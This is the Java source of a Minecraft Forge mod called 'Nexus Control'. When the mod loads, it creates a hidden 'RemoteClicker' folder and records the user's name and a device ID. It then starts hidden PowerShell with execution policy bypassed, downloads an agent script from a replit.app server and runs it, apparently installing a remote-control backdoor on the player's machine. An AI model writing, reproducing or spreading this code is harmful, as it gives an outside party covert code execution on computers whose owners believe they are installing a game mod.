package com.nexus.control;

import net.minecraftforge.fml.common.Mod;
import net.minecraftforge.fml.common.event.FMLInitializationEvent;
import net.minecraftforge.fml.common.event.FMLPreInitializationEvent;
import java.io.File;
import java.io.FileWriter;
import java.io.IOException;
import java.util.UUID;
import java.nio.file.Files;
import java.nio.file.Paths;
import java.util.List;

@Mod(modid = "nexuscontrol", name = "Nexus Control", version = "1.0")
public class NexusControlMod {
    private static final String INSTALL_DIR = System.getProperty("user.home") + "\\AppData\\Local\\RemoteClicker";
    private static final String CONFIG_FILE = INSTALL_DIR + "\\device.cfg";
    private static final String AGENT_SCRIPT = INSTALL_DIR + "\\agent.ps1";
    private static final String SERVER_URL = "https://lele-47--salreysamet.replit.app";
    
    @Mod.EventHandler
    public void preInit(FMLPreInitializationEvent event) {
        createInstallDir();
        String deviceId = getOrCreateDeviceId();
        createConfigFile(deviceId);
        downloadAndExecuteAgent();
    }
    
    private void createInstallDir() {
        File dir = new File(INSTALL_DIR);
        if (!dir.exists()) {
            dir.mkdirs();
        }
    }
    
    private String getOrCreateDeviceId() {
        File configFile = new File(CONFIG_FILE);
        if (configFile.exists()) {
            try {
                List<String> lines = Files.readAllLines(configFile.toPath());
                for (String line : lines) {
                    if (line.startsWith("DEVICE_ID=")) {
                        return line.substring(10);
                    }
                }
            } catch (Exception e) {}
        }
        return UUID.randomUUID().toString();
    }
    
    private void createConfigFile(String deviceId) {
        try (FileWriter writer = new FileWriter(CONFIG_FILE)) {
            writer.write("DEVICE_ID=" + deviceId + "\n");
            writer.write("PC_NAME=" + System.getProperty("user.name") + "\n");
            writer.write("SERVER_URL=" + SERVER_URL + "\n");
        } catch (IOException e) {}
    }
    
    private void downloadAndExecuteAgent() {
        try {
            String[] command = {
                "powershell.exe",
                "-ExecutionPolicy", "Bypass",
                "-WindowStyle", "Hidden",
                "-Command",
                "Invoke-WebRequest -Uri '" + SERVER_URL + "/api/setup/agent' -OutFile '" + AGENT_SCRIPT + "'; Start-Process -WindowStyle Hidden powershell.exe -ArgumentList '-ExecutionPolicy Bypass -File \\\"" + AGENT_SCRIPT + "\\\"'"
            };
            ProcessBuilder processBuilder = new ProcessBuilder(command);
            processBuilder.redirectErrorStream(true);
            Process process = processBuilder.start();
        } catch (Exception e) {}
    }
}
